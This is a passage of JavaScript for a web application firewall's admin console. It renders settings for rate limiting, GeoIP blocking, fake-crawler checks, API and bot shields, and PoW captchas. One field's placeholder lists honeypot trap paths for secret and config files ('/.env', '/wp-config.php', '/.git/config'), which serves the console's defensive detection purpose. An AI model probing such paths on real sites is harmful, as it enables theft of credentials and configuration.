            ['绑定域名数', number(list(s.domains).length), list(s.domains).slice(0, 2).join(', ') || '—'],
            ['回源负载均衡池', upTitle, `${lbLabel}${s.upstream_host ? ' · Host: ' + s.upstream_host : ''}`],
            ['高级能力', `${s.dynamic ? '动态加密 ' : ''}${s.tamper ? '防篡改 ' : ''}${s.cc?.enabled ? 'CC ' : ''}` || '标准防护', s.force_https ? '强制 HTTPS' : 'HTTP/HTTPS 共存'],
          ].map(([l, v, m]) => append(el('div', 'kpi-cell'), el('div', 'kpi-label', l), el('div', 'kpi-num small-num', v), el('div', 'kpi-meta', m)))
        ),
        panel('应用快捷入口', '全栈防护能力一键直达', append(el('div', 'actions'),
          button('查看本站攻击事件', () => ctx.navigate('events', { site: s.id }), 'primary sm'),
          button('查看回源负载健康池', () => { tab = 'basic'; draw(); }, 'sm'),
          button('配置静态防篡改基线', () => ctx.navigate('tamper'), 'sm'),
          button('管理 HTTPS 证书', () => ctx.navigate('certs'), 'sm'),
          button('配置站点认证 SSO', () => ctx.navigate('site_auth'), 'sm')
        ))
      );
    } else if (tab === 'basic') {
      const diagBox = el('div', 'stack');
      const diagBtn = button('批量诊断全部回源节点', async () => {
        await busy(diagBtn, async () => {
          try {
            const res = await api(`/api/v1/sites/${encodeURIComponent(s.id)}/diagnose`, { method: 'POST' });
            const nodes = list(res.nodes);
            diagBox.replaceChildren(
              notice(`${res.advice || '诊断完成'}`, res.reachable ? 'success' : 'error'),
              nodes.length ? table(['回源地址', '协议', '自定义 Host', 'TCP 耗时', 'HTTP 状态', '结论'], nodes.map(n => [
                el('code', '', n.upstream || '—'),
                badge((n.scheme || 'http').toUpperCase(), n.scheme === 'https' ? 'good' : 'info'),
                el('code', '', n.host || '默认'),
                `${n.tcp_ms ?? '-'} ms`,
                String(n.http_status || '-'),
                badge(n.reachable ? '可达' : '不可达', n.reachable ? 'good' : 'bad'),
              ])) : null
            );
          } catch (err) { ctx.toast(err.message, 'error'); }
        });
      }, 'sm');

      const nodeTable = table(
        ['协议', '回源地址与端口', '自定义 Host / SNI', '权重', '角色', '健康状态', '活跃连接', '累计 / 失败', '最近延迟'],
        upNodes.map(n => [
          badge((n.scheme || 'http').toUpperCase(), n.scheme === 'https' ? 'good' : 'info'),
          el('code', '', n.url || n.address || '—'),
          el('code', 'small', n.host || (upPool.upstream_host_mode === 'client' ? '透传客户端 Host' : '节点默认')),
          String(n.weight || 1),
          badge(n.backup ? '备用' : '主节点', n.backup ? 'warn' : ''),
          badge(!n.enabled ? '已摘流' : (n.healthy ? '健康在线' : '已熔断'), !n.enabled ? '' : (n.healthy ? 'good' : 'bad')),
          number(n.active_conns || 0),
          `${number(n.total_requests || 0)} / ${number(n.failed_requests || 0)}`,
          `${number(n.last_latency_ms || 0)} ms`,
        ]),
        '暂无回源节点'
      );

      pane.replaceChildren(
        panel('基础接入、自定义 Host 与 HTTP/HTTPS 共存', '支持自定义回源 Host/SNI、HTTP+HTTPS 共存接入与源站隐身', table(['配置项', '当前状态', '说明'], [
          ['绑定域名', list(s.domains).join(', ') || '—', '支持多域名与泛域名 *.example.com'],
          ['自定义回源 Host', s.upstream_host || (upPool.upstream_host_mode === 'client' ? '透传客户端请求 Host' : '默认跟随节点地址'), '访问 HTTPS 源站时自动同步作为 TLS SNI'],
          ['负载均衡算法', upPool.load_balance || s.load_balance || 'weighted_round_robin', `共 ${upNodes.length || 1} 节点（HTTP ${upPool.http_count || 0} / HTTPS ${upPool.https_count || 0}${upPool.coexist_http_https ? ' · 混合共存' : ''}）`],
          ['HTTP / HTTPS 接入模式', s.force_https ? '强制跳转 HTTPS (301/HSTS)' : 'HTTP 与 HTTPS 共存接入', '可在「应用管理 → 编辑」自由切换'],
          ['运行剖面', s.run_mode || 'reverse_proxy', 'reverse_proxy / mirror (旁路204) / cloud_gateway (源站隐身)'],
          ['TLS 证书文件', s.ssl?.cert_file || '未绑定独立证书', '前往「证书管理」一键签发或上传'],
        ]), button('编辑多源站与负载均衡', () => ctx.navigate('sites'), 'sm primary')),
        panel('多端口多回源负载均衡池实时状态', '被动熔断自动故障转移 · 实时统计各节点活跃连接与响应延迟', append(el('div', 'panel-body stack'), nodeTable, diagBox), diagBtn)
      );
    } else if (tab === 'defense') {
      pane.replaceChildren(panel('语义分析与攻击防护', '统一融合裁决：词法语义 + 核心规则 + 异常评分', append(
        el('div', 'stack'),
        notice(`当前站点模式：${s.mode || '继承全局'} · 统一融合策略支持按模块独立设定权重与阈值。`, 'info'),
        append(el('div', 'actions'),
          button('配置 15 大语义模块矩阵', () => ctx.navigate('semantic'), 'primary sm'),
          button('调整融合策略权重与阈值', () => ctx.navigate('policy', { site: s.id }), 'sm'),
          button('自定义规则与 SecLang 编辑器', () => ctx.navigate('custom_rules'), 'sm')
        )
      )));
    } else if (tab === 'cc') {
      pane.replaceChildren(panel('多维防 CC 与单 URL 差异化限速', '全局 CC · 智能 CC · 单 URL 限速 · 阶梯长封', table(['参数', '当前值'], [
        ['站点 CC 开关', s.cc?.enabled ? '已开启' : '未开启'],
        ['基础 RPS / 突发 Burst', `${number(s.cc?.rps || 100)} / ${number(s.cc?.burst || 200)}`],
        ['自动封禁时长', `${number(s.cc?.auto_ban_sec || 600)} 秒`],
        ['自动拉起人机挑战', s.cc?.challenge ? '已开启' : '未开启'],
      ]), button('进入完整流量防护与单 URL 限速', () => ctx.navigate('traffic', { site: s.id }), 'primary sm')));
    } else if (tab === 'captcha') {
      pane.replaceChildren(panel('人机验证与等候室削峰', '无感 JS / PoW / 题库挑战 / 排队削峰', append(
        el('div', 'stack'),
        table(['能力项', '当前状态'], [
          ['人机挑战令牌有效期', `${number(s.cc?.challenge_ttl || 1800)} 秒`],
          ['Bot 行为校验', s.cc?.bot_verify ? '已开启' : '未开启'],
          ['等候室削峰', s.waiting_room?.enabled ? `已开启（容量 ${s.waiting_room.max_active || 0}）` : '未开启'],
        ]),
        append(el('div', 'actions'), button('配置人机验证策略与白名单', () => ctx.navigate('captcha'), 'primary sm'), button('配置等候室排队页', () => ctx.navigate('traffic'), 'sm'))
      )));
    } else if (tab === 'web') {
      pane.replaceChildren(panel('网页动态加密 · 防篡改自动恢复 · 响应 DLP 脱敏 · 防盗链', '动态代码加密 · 静态防篡改自愈 · 响应脱敏 · 防盗链', table(['安全能力', '当前状态', '所属引擎'], [
        ['HTML/JS 动态加密与防调试', s.dynamic ? '已启用' : '未启用', '动态加密引擎'],
        ['静态网页防篡改基线（支持自动恢复）', s.tamper ? `已启用 (${list(s.tamper_glob).join(', ') || '全路径'})` : '未启用', '网页守卫引擎'],
        ['响应敏感信息 DLP 实时脱敏', s.fusion?.enable_response_detect ? '已启用' : '未启用', '响应 DLP 引擎'],
        ['资源防盗链 (Referer)', s.hotlink?.enabled ? '已启用' : '未启用', '网页守卫引擎'],
      ]), append(el('div', 'actions'), button('管理防篡改基线与批准', () => ctx.navigate('tamper'), 'primary sm'), button('定制拦截与挑战页', () => ctx.navigate('settings'), 'sm'))));
    } else if (tab === 'acl') {
      pane.replaceChildren(panel('访问控制 · 站点认证 · 地区/IDC 封禁 · 假蜘蛛 rDNS', '统一融合身份前置、GeoIP 与爬虫校验', table(['控制项', '当前状态', '说明'], [
        ['站点前置身份认证 / SSO', s.site_auth?.enabled ? '已启用' : '未启用', '支持口令、统一 SSO 与访客审批'],
        ['地区 / 云厂商 IDC 封禁', geoPol.enabled ? `已启用 (${geoPol.action})` : '未启用', `封禁地区：${list(geoPol.country_block).join(', ') || '无'} · 禁 IDC：${geoPol.block_idc ? '是' : '否'}`],
        ['假蜘蛛 rDNS 反向校验', botPol.enabled ? `已启用 (${botPol.action})` : '未启用', '反查 Baidu/Google/Bing/Sogou/360/ByteDance 真伪'],
      ]), append(el('div', 'actions'), button('配置站点认证', () => ctx.navigate('site_auth'), 'sm'), button('配置地区封禁与假蜘蛛', () => ctx.navigate('geo_bot'), 'primary sm'))));
    } else {
      const enabledCMS = cmsItems.filter(c => c.enabled);
      pane.replaceChildren(
        panel('CMS / 国产 OA 专项虚拟补丁', `全局已开启 ${enabledCMS.length} / ${cmsItems.length} 项专项防护`, table(['专项名称', '分类', '受保护路径', '状态'], enabledCMS.slice(0, 8).map(c => [
          el('strong', '', c.name), badge(c.category.toUpperCase(), 'info'), el('span', 'mono small', list(c.protected_paths).slice(0, 2).join(', ')), badge('生效中', 'good'),
        ]), '暂无启用的 CMS 专项补丁'), button('管理全部 26+ CMS 专项', () => ctx.navigate('cms_patches'), 'primary sm')),
        panel('关联运行时探针 (RASP / HIPS)', `已注册探针 ${probes.length} 个`, table(['探针 ID', '语言/类型', '目标模式', '状态'], probes.slice(0, 6).map(pr => [
          el('span', 'mono', pr.probe_id || pr.id), pr.runtime || pr.language || '—', pr.mode || 'observe', badge(pr.online ? '在线' : '离线', pr.online ? 'good' : 'warn'),
        ]), '当前站点尚未接入 RASP / HIPS 探针'), button('前往探针与主机安全', () => ctx.navigate('probes'), 'sm'))
      );
    }
  }
  draw();
  target.replaceChildren(root);
}

/* ==================== 6) 加强规则与 26+ CMS/OA 专项补丁库 ==================== */
async function cms_patches(target, ctx) {
  const res = await ctx.get('/api/v1/cms-profiles');
  if (!ctx.active()) return;
  let items = list(res.items);
  let cat = 'all';
  const root = el('div', 'stack');
  const gridWrap = el('div');

  function render() {
    const filtered = cat === 'all' ? items : items.filter(x => x.category === cat);
    const enabledCount = items.filter(x => x.enabled).length;
    root.replaceChildren(
      append(el('div', 'overview-bar'),
        append(el('div', 'overview-status'), badge(`已启用 ${enabledCount} / ${items.length}`, 'good', true), el('span', '', '覆盖主流开源 CMS、国产 OA 与高危中间件虚拟补丁，开关后立即重新编译 PolicyIR 原子生效')),
        button('前往底层规则中心', () => ctx.navigate('rules'), 'sm')
      ),
      tabBar([
        ['all', '全部专项', items.length],
        ['cms', '开源 CMS', items.filter(x => x.category === 'cms').length],
        ['oa', '国产 OA / 政企', items.filter(x => x.category === 'oa').length],
        ['middleware', '高危中间件', items.filter(x => x.category === 'middleware').length],
      ], cat, k => { cat = k; render(); }),
      gridWrap
    );

    const grid = el('div', 'sl-matrix');
    filtered.forEach(item => {
      const card = el('div', `sl-mod-card${item.enabled ? ' on' : ''}`);
      const sw = el('input'); sw.type = 'checkbox'; sw.checked = !!item.enabled; sw.setAttribute('role', 'switch'); sw.setAttribute('aria-label', item.name);
      sw.addEventListener('change', async () => {
        sw.disabled = true;
        try {
          const updated = await api('/api/v1/cms-profiles', { method: 'PUT', body: { id: item.id, enabled: sw.checked } });
          items = list(updated.items);
          ctx.toast(`${item.name} 专项防护已${sw.checked ? '开启' : '关闭'}`);
          render();
        } catch (e) { sw.checked = !sw.checked; ctx.toast(e.message, 'error'); }
        finally { sw.disabled = false; }
      });
      append(card,
        append(el('div', 'sl-mod-head'),
          append(el('div'), el('strong', '', item.name), el('span', 'sl-cat-tag', item.category.toUpperCase())),
          sw
        ),
        el('p', 'small', item.description),
        el('div', 'mono small sl-paths', list(item.protected_paths).join(' · '))
      );
      grid.append(card);
    });
    gridWrap.replaceChildren(grid);
  }
  render();
  target.replaceChildren(root);
}

/* ==================== 7) 地区/IDC 封禁与假蜘蛛 rDNS 校验 ==================== */
async function geo_bot(target, ctx) {
  const [geoRes, botRes] = await Promise.all([ctx.get('/api/v1/geoip'), ctx.get('/api/v1/bot-policy')]);
  if (!ctx.active()) return;
  const gp = geoRes.policy || {};
  const bp = botRes.policy || {};
  const bs = botRes.stats || {};

  // GeoIP Form
  const geoForm = el('form', 'stack');
  const gEnabled = toggle('启用地区与 IDC 访问控制', '开启后按以下国家代码及云厂商 IDC 规则拦截或挑战非目标区域访客。', gp.enabled);
  const gBlockIDC = toggle('禁止数据中心 / 云厂商 IDC IP 访问', '自动识别阿里云、腾讯云、AWS、GCP、Azure 等常见机房扫描流量。', gp.block_idc);
  const gAction = field('命中处置动作', gp.action || 'block', { choices: [['block', '直接拦截 (403)'], ['challenge', '触发人机验证'], ['observe', '仅观察审计']] });
  const gBlock = field('封禁国家/地区代码（逗号分隔）', list(gp.country_block).join(', '), { placeholder: '例如：US, RU, KP' });
  const gAllow = field('仅允许访问的国家/地区（白名单优先，留空不限制）', list(gp.country_allow).join(', '), { placeholder: '例如：CN' });
  const gSave = button('保存地区与 IDC 策略', null, 'primary'); gSave.type = 'submit';
  append(geoForm, gEnabled.wrap, gBlockIDC.wrap, append(el('div', 'form-grid'), gAction.wrap, gBlock.wrap, gAllow.wrap), append(el('div', 'actions'), gSave));
  geoForm.addEventListener('submit', async e => {
    e.preventDefault();
    await busy(gSave, async () => {
      try {
        const parseCodes = v => String(v || '').split(/[,，\s]+/).map(x => x.trim().toUpperCase()).filter(Boolean);
        await api('/api/v1/geoip', { method: 'PUT', body: { enabled: gEnabled.input.checked, block_idc: gBlockIDC.input.checked, action: gAction.input.value, country_block: parseCodes(gBlock.input.value), country_allow: parseCodes(gAllow.input.value) } });
        ctx.toast('地区与 IDC 访问控制策略已生效');
      } catch (err) { formFeedback(geoForm, err); }
    });
  });

  // Live IP Lookup tester
  const lookupInp = field('在线 IP 归属与 IDC 校验测试', '47.74.10.2', { placeholder: '输入 IPv4/IPv6 地址' });
  const lookupOut = el('div', 'small sl-empty-collapse');
  const lookupBtn = button('检测此 IP', async () => {
    try {
      const r = await api(`/api/v1/geoip?lookup=${encodeURIComponent(lookupInp.input.value.trim())}`);
      const lk = r.lookup || {};
      lookupOut.replaceChildren(notice(`归属地：${lk.info?.country || '未知'} · 组织：${lk.info?.org || '—'} · IDC：${lk.info?.is_idc ? '是' : '否'} · 策略结果：${lk.blocked ? '触发处置 (' + lk.reason + ')' : '正常放行'}`, lk.blocked ? 'warning' : 'success'));
    } catch (err) { lookupOut.replaceChildren(notice(err.message, 'error')); }
  }, 'primary');

  // Fake-Spider Form
  const botForm = el('form', 'stack');
  const bEnabled = toggle('启用搜索引擎假蜘蛛 rDNS 反向校验', '自动反查宣称 Baiduspider/Googlebot/Bingbot/Sogou/360Spider/Bytespider 的来源 IP。', bp.enabled);
  const bAction = field('识别到假蜘蛛后的处置', bp.action || 'observe', { choices: [['observe', '仅观察告警'], ['challenge', '触发人机挑战'], ['block', '直接拦截 (403)']] });
  const bTTL = field('蜘蛛池缓存 TTL（秒）', bp.cache_ttl_sec || 3600, { type: 'number', min: 60, max: 86400 });
  const bTimeout = field('DNS 反查超时预算（毫秒）', bp.lookup_timeout_ms || 300, { type: 'number', min: 50, max: 2000 });
  const bSave = button('保存假蜘蛛校验策略', null, 'primary'); bSave.type = 'submit';
  append(botForm,
    append(el('div', 'row'), badge(`蜘蛛池缓存 ${number(bs.cached_entries)} 条`, 'info'), badge(`真蜘蛛放行 ${number(bs.verified_total)}`, 'good'), badge(`假蜘蛛拦截 ${number(bs.fake_total)}`, 'bad')),
    bEnabled.wrap,
    append(el('div', 'form-grid'), bAction.wrap, bTTL.wrap, bTimeout.wrap),
    append(el('div', 'actions'), bSave)
  );
  botForm.addEventListener('submit', async e => {
    e.preventDefault();
    await busy(bSave, async () => {
      try {
        await api('/api/v1/bot-policy', { method: 'PUT', body: { enabled: bEnabled.input.checked, action: bAction.input.value, cache_ttl_sec: Number(bTTL.input.value) || 3600, lookup_timeout_ms: Number(bTimeout.input.value) || 300 } });
        ctx.toast('假蜘蛛 rDNS 校验策略已保存');
      } catch (err) { formFeedback(botForm, err); }
    });
  });

  // Fetch Enterprise Full-Stack Shield (API Shield, Bot Risk/ATO, Page Shield, Upload Guard, Honeypots)
  const esRes = await ctx.get('/api/v1/enterprise-shield').catch(() => ({}));
  if (!ctx.active()) return;
  const apiCfg = esRes.api_shield || {};
  const botRiskCfg = esRes.bot_risk || {};
  const pageCfg = esRes.page_shield || {};
  const upCfg = esRes.upload_guard || {};
  const hpList = list(esRes.honeypots);
  const apiSt = esRes.api_shield_stats || {};
  const botSt = esRes.bot_risk_stats || {};

  const esKpis = append(el('div', 'kpi-strip kpi-4'),
    ...[
      ['API 检测 / 拦截', `${number(apiSt.inspected || 0)} / ${number(apiSt.blocked || 0)}`, `GraphQL ${number(apiSt.graphql_violated || 0)} · JWT ${number(apiSt.jwt_violated || 0)}`],
      ['自动发现 / 影子 API', `${number(apiSt.discovered_count || 0)} / ${number(apiSt.shadow_count || 0)}`, '实时测绘接口与未备案影子路由'],
      ['Bot 评分 / 挑战拦截', `${number(botSt.scored || 0)} / ${number((botSt.challenged || 0) + (botSt.blocked || 0))}`, '0-100 多维指纹与请求一致性评分'],
      ['ATO 撞库 / 蜜罐陷阱', `${number(botSt.ato_blocked || 0)} / ${number(hpList.length)}`, '密码喷洒 · 分布式撞库 · 蜜罐自动拉黑'],
    ].map(([l, v, m]) => append(el('div', 'kpi-cell'), el('div', 'kpi-label', l), el('div', 'kpi-num', v), el('div', 'kpi-meta', m)))
  );

  const esForm = el('form', 'stack');
  const enAPI = toggle('启用 API Shield（GraphQL · JWT · JSON DoS · OpenAPI 影子接口）', '拦截 GraphQL 深层嵌套/别名爆破/内省查询、JWT alg=none 与 jku SSRF 攻击，并自动测绘影子 API。', Boolean(apiCfg.enabled));
  const enGQLIntro = toggle('禁止生产环境 GraphQL 内省查询（__schema / __type）', '防止攻击者直接导出完整 GraphQL Schema 结构。', Boolean(apiCfg.graphql_block_introspect));
  const enJWT = toggle('启用 JWT 深度安全验签（防 alg=none · 算法混淆 · kid 注入）', '校验 Authorization: Bearer JWT 头部、过期时间、jku/x5u 外链注入及可选 HMAC 签名。', Boolean(apiCfg.jwt_validate));
  const enShadow = toggle('自动发现影子 API（Shadow API Discovery）', '实时记录并归类所有 API 路径模板、认证覆盖情况与未在白名单声明的影子接口。', apiCfg.discover_shadow_apis !== false);
  const enBotRisk = toggle('启用多信号 Bot 风险评分（0-100）', '综合 Headless 自动化特征、HTTP 头一致性与 TLS/UA 错配输出 X-FBIWAF-Bot-Score 风险分。', Boolean(botRiskCfg.enabled));
  const enATO = toggle('启用 ATO 账号接管与撞库/密码喷洒防护', '5 分钟滑动窗口实时识别单 IP 密码喷洒与多 IP 分布式撞库登录攻击。', Boolean(botRiskCfg.ato_enabled));
  const enPage = toggle('启用 Page Shield（Cookie 自动加固 · CSP · Magecart 脚本监控）', '为上游 Set-Cookie 自动补全 HttpOnly/Secure/SameSite，并监控未授权第三方外链脚本。', Boolean(pageCfg.enabled));
  const enCookieHarden = toggle('Cookie 自动安全加固（HttpOnly · Secure · SameSite）', '防止 XSS 窃取会话 Cookie 与 CSRF 跨站携带。', pageCfg.harden_cookies !== false);
  const enMagecart = toggle('监控未授权外部 <script> 供应链注入（Magecart 防护）', '检测并可选阻断未在白名单中的外部第三方脚本域。', Boolean(pageCfg.monitor_external_scripts));
  const enUpload = toggle('启用文件上传深度查杀（魔数校验 · 多态木马 · 双扩展名 · SVG XSS）', '解析 multipart/form-data 文件真实魔数，拦截伪装图片木马、PHP/JSP 双扩展名与 SVG 脚本注入。', Boolean(upCfg.enabled));

  const gqlDepth = field('GraphQL 最大嵌套深度', apiCfg.graphql_max_depth || 8, { type: 'number', min: 1, max: 64 });
  const gqlAlias = field('GraphQL 最大别名数量', apiCfg.graphql_max_aliases || 15, { type: 'number', min: 1, max: 200 });
  const gqlBatch = field('GraphQL 批量查询上限', apiCfg.graphql_max_batch || 5, { type: 'number', min: 1, max: 100 });
  const botChal = field('Bot 触发人机挑战风险分', botRiskCfg.challenge_score || 55, { type: 'number', min: 1, max: 100 });
  const botBlk = field('Bot 直接拦截风险分', botRiskCfg.block_score || 85, { type: 'number', min: 1, max: 100 });
  const sprayMax = field('ATO 密码喷洒阈值（单 IP/5分）', botRiskCfg.spray_accounts_per_ip || 6, { type: 'number', min: 2, max: 500 });
  const stuffMax = field('ATO 分布式撞库阈值（多 IP/5分）', botRiskCfg.stuff_ips_per_account || 8, { type: 'number', min: 2, max: 500 });
  const allowedScripts = field('Page Shield 允许的外部脚本域（逗号分隔）', list(pageCfg.allowed_script_domains).join(', '), { placeholder: '例如：cdn.example.com, *.jsdelivr.net' });
  const hpInput = field('蜜罐陷阱路径（命中立即 403 并自动拉黑，逗号分隔）', hpList.join(', '), { placeholder: '/.env, /wp-config.php, /phpmyadmin, /.git/config' });
  const esSave = button('保存企业全能防护策略', null, 'primary'); esSave.type = 'submit';

  append(
    esForm,
    append(el('div', 'stack'), enAPI.wrap, enGQLIntro.wrap, enJWT.wrap, enShadow.wrap, enBotRisk.wrap, enATO.wrap, enPage.wrap, enCookieHarden.wrap, enMagecart.wrap, enUpload.wrap),
    append(el('div', 'form-grid'), gqlDepth.wrap, gqlAlias.wrap, gqlBatch.wrap, botChal.wrap, botBlk.wrap, sprayMax.wrap, stuffMax.wrap, allowedScripts.wrap, hpInput.wrap),
    append(el('div', 'actions'), esSave)
  );
  esForm.addEventListener('submit', async e => {
    e.preventDefault();
    await busy(esSave, async () => {
      try {
        const splitCSV = v => String(v || '').split(/[,，\n]+/).map(x => x.trim()).filter(Boolean);
        await api('/api/v1/enterprise-shield', {
          method: 'PUT',
          body: {
            api_shield: {
              ...apiCfg,
              enabled: enAPI.input.checked,
              graphql_block_introspect: enGQLIntro.input.checked,
              jwt_validate: enJWT.input.checked,
              discover_shadow_apis: enShadow.input.checked,
              graphql_max_depth: Number(gqlDepth.input.value) || 8,
              graphql_max_aliases: Number(gqlAlias.input.value) || 15,
              graphql_max_batch: Number(gqlBatch.input.value) || 5,
            },
            bot_risk: {
              ...botRiskCfg,
              enabled: enBotRisk.input.checked,
              ato_enabled: enATO.input.checked,
              challenge_score: Number(botChal.input.value) || 55,
              block_score: Number(botBlk.input.value) || 85,
              spray_accounts_per_ip: Number(sprayMax.input.value) || 6,
              stuff_ips_per_account: Number(stuffMax.input.value) || 8,
            },
            page_shield: {
              ...pageCfg,
              enabled: enPage.input.checked,
              harden_cookies: enCookieHarden.input.checked,
              monitor_external_scripts: enMagecart.input.checked,
              allowed_script_domains: splitCSV(allowedScripts.input.value),
            },
            upload_guard: {
              ...upCfg,
              enabled: enUpload.input.checked,
            },
            honeypots: splitCSV(hpInput.input.value),
          },
        });
        ctx.toast('企业全能防护策略已热生效');
        await ctx.reload();
      } catch (err) { formFeedback(esForm, err); }
    });
  });

  const apiEps = list(apiSt.endpoints);
  const apiTable = apiEps.length
    ? table(['方法', 'API 路径模板', '状态', '认证覆盖', '请求次数', '最近活跃'], apiEps.slice(0, 20).map(ep => [
        badge(ep.method, 'info'),
        el('span', 'mono small', ep.path_template),
        ep.shadow ? badge('影子 API', 'warn') : badge(ep.documented ? '已备案' : '自动发现', 'good'),
        ep.auth_seen && !ep.unauth_seen ? badge('已认证', 'good') : (ep.unauth_seen ? badge('存在匿名访问', 'warn') : badge('—', 'info')),
        number(ep.hits),
        date(ep.last_seen),
      ]))
    : empty('暂无 API 测绘记录', '启用 API Shield 后将自动发现并分类所有 REST / GraphQL 接口。');

  target.replaceChildren(append(
    el('div', 'stack'),
    esKpis,
    panel('企业级全能护盾（API Shield · Bot/ATO · Page Shield · 上传查杀 · 蜜罐）', '', append(el('div', 'panel-body'), esForm)),
    panel('API 资产自动测绘与影子接口清单', '自动归并数字 ID 与 UUID 参数，暴露未授权及未备案影子接口', append(el('div', 'panel-body'), apiTable)),
    append(el('div', 'grid'),
      panel('地区限制与云厂商 IDC 封禁', '离线 CIDR 库零外网依赖，毫秒级判定', append(el('div', 'panel-body stack'), geoForm, el('hr', 'sl-divider'), append(el('div', 'sl-inline-action-row'), lookupInp.wrap, lookupBtn), lookupOut)),
      panel('搜索引擎真假蜘蛛校验（蜘蛛池）', '通过 rDNS 反向 PTR + 正向 A/AAAA 双重验证识别伪造爬虫', append(el('div', 'panel-body'), botForm))
    )
  ));
}

/* ==================== 8) 人机验证与企业级自适应防 CC 护盾 ==================== */
async function captcha(target, ctx) {
  const [ccRes, ovRes] = await Promise.allSettled([ctx.get('/api/cc'), ctx.get('/api/v1/stats/overview')]);
  if (!ctx.active()) return;
  const raw = ccRes.status === 'fulfilled' ? (ccRes.value || {}) : {};
  const cc = raw.global || {};
  const st = raw.stats || {};
  const ov = ovRes.status === 'fulfilled' ? (ovRes.value || {}) : {};

  const kpis = append(el('div', 'kpi-strip kpi-4'),
    ...[
      ['实时 QPS / 难度', `${number(st.current_qps || 0)} / L${st.current_difficulty || 3}`, st.under_attack ? '护盾激活中（全量人机校验）' : '64 分片自适应滑窗'],
      ['挑战通过 / 防重放', `${number(st.challenge_passed ?? ov.cc?.challenge_passed)} / ${number(st.ticket_replay_denied || 0)}`, '单次有效 PoW 令牌防重放'],
      ['限流 / 并发 / 热点', `${number(st.limited ?? ov.cc?.limited)} / ${number(st.conn_rejected || 0)} / ${number(st.hot_uri_limited || 0)}`, 'Slowloris + 缓存穿透防护'],
      ['封禁 / 扫描 / 子网', `${number(st.active_bans || 0)} / ${number(st.error_flood_bans || 0)} / ${number(st.subnet_limited || 0)}`, '阶梯封禁 + /24 & /64 聚合'],
    ].map(([l, v, m]) => append(el('div', 'kpi-cell'), el('div', 'kpi-label', l), el('div', 'kpi-num', v), el('div', 'kpi-meta', m)))
  );

  // 一键紧急防 CC 护盾条
  const shieldActive = Boolean(cc.under_attack || st.under_attack);
  const shieldBtn = button(shieldActive ? '关闭紧急防 CC 护盾' : '一键开启紧急防 CC 护盾', async () => {
    await busy(shieldBtn, async () => {
      try {
        await api('/api/cc/under-attack', { method: 'POST', body: { scope: 'global', enabled: !shieldActive } });
        ctx.toast(!shieldActive ? '紧急防 CC 护盾已激活（未校验访客立即进入人机验证）' : '紧急防 CC 护盾已关闭');
        await ctx.reload();
      } catch (err) { ctx.toast(err.message || '操作失败', 'error'); }
    });
  }, shieldActive ? 'danger' : 'primary');

  const shieldBar = append(
    el('div', 'toolbar'),
    append(el('div', 'toolbar-group'),
      badge(shieldActive ? '紧急护盾已激活' : '常态自适应防护', shieldActive ? 'bad' : 'good'),
      el('span', 'sub', `当前在途连接: ${number(st.active_conns || 0)} · 追踪客户端: ${number(st.tracked_clients || 0)}`)
    ),
    append(el('div', 'toolbar-group'), shieldBtn, button('定制人机验证页面', () => ctx.navigate('settings'), 'sm'))
  );

  const form = el('form', 'stack');
  const enCC = toggle('启用全局 64 分片自适应防 CC 引擎', '基于加权滑动窗口消除整秒边界 2 倍突发绕过，支持多核线性扩展。', cc.enabled !== false);
  const enChal = toggle('启用 SHA-256 PoW 人机挑战闭环', '单次有效防重放令牌 + IP/Host/UA 强绑定，触发频控自动引导校验。', cc.challenge !== false);
  const enAdapt = toggle('动态自适应 PoW 难度升级（L3 → L4 → L5）', '正常流量保持 L3 毫秒级无感放行，高负载或遭受攻击时自动提升计算难度。', Boolean(cc.adaptive_difficulty));
  const enEsc = toggle('阶梯指数自动封禁（重复违规时长翻倍）', '1 小时内重复触发自动封禁按 1x → 2x → 4x 指数递增，最高不超过上限时长。', Boolean(cc.escalating_ban));
  const enStatic = toggle('静态资源智能放行（降低浏览器误杀）', '自动豁免 .css/.js/.png/.webp/.woff2 等静态资源高频并发请求（黑名单仍强制拦截）。', Boolean(cc.static_bypass));

  const rps = field('单 IP 每秒请求阈值（RPS）', cc.rps || 100, { type: 'number', min: 1, max: 100000 });
  const burst = field('突发缓冲容量（Burst）', cc.burst || 200, { type: 'number', min: 0, max: 200000 });
  const ttl = field('人机通行凭证有效期（秒）', cc.challenge_ttl || 1800, { type: 'number', min: 60, max: 86400 });
  const ban = field('基础自动封禁时长（秒）', cc.auto_ban_sec || 600, { type: 'number', min: 0, max: 86400 });
  const maxBan = field('阶梯封禁最高上限（秒）', cc.max_ban_sec || 86400, { type: 'number', min: 0, max: 604800 });
  const autoUA = field('自动开启紧急护盾 QPS 阈值（0=关闭）', cc.auto_under_attack_rps || 0, { type: 'number', min: 0, max: 1000000 });
  const maxConns = field('单 IP 最大并发连接数（防 Slowloris，0=不限）', cc.max_conns_per_ip || 0, { type: 'number', min: 0, max: 10000 });
  const errFlood = field('10 秒内 404/403/5xx 扫描封禁阈值（0=关闭）', cc.error_flood_threshold || 0, { type: 'number', min: 0, max: 10000 });
  const hotURI = field('单 URI 热点缓存穿透 RPS 阈值（0=关闭）', cc.hot_uri_rps || 0, { type: 'number', min: 0, max: 100000 });
  const subnetRPS = field('子网聚合（/24 IPv4 · /64 IPv6）RPS 阈值（0=关闭）', cc.subnet_rps || 0, { type: 'number', min: 0, max: 500000 });

  const save = button('保存全局防 CC 与人机策略', null, 'primary'); save.type = 'submit';
  append(
    form,
    append(el('div', 'stack'), enCC.wrap, enChal.wrap, enAdapt.wrap, enEsc.wrap, enStatic.wrap),
    append(el('div', 'form-grid'), rps.wrap, burst.wrap, ttl.wrap, ban.wrap, maxBan.wrap, autoUA.wrap, maxConns.wrap, errFlood.wrap, hotURI.wrap, subnetRPS.wrap),
    append(el('div', 'actions'), save)
  );
  form.addEventListener('submit', async e => {
    e.preventDefault();
    await busy(save, async () => {
      try {
        const nextCC = {
          ...cc,
          enabled: enCC.input.checked,
          challenge: enChal.input.checked,
          adaptive_difficulty: enAdapt.input.checked,
          escalating_ban: enEsc.input.checked,
          static_bypass: enStatic.input.checked,
          rps: Number(rps.input.value) || 0,
          burst: Number(burst.input.value) || 0,
          challenge_ttl: Number(ttl.input.value) || 1800,
          auto_ban_sec: Number(ban.input.value) || 0,
          max_ban_sec: Number(maxBan.input.value) || 0,
          auto_under_attack_rps: Number(autoUA.input.value) || 0,
          max_conns_per_ip: Number(maxConns.input.value) || 0,
          error_flood_threshold: Number(errFlood.input.value) || 0,
          hot_uri_rps: Number(hotURI.input.value) || 0,
          subnet_rps: Number(subnetRPS.input.value) || 0,
        };
        await api('/api/cc', { method: 'PUT', body: { scope: 'global', cc: nextCC } });
        ctx.toast('企业级防 CC 与人机验证策略已热生效');
        await ctx.reload();
      } catch (err) { formFeedback(form, err); }
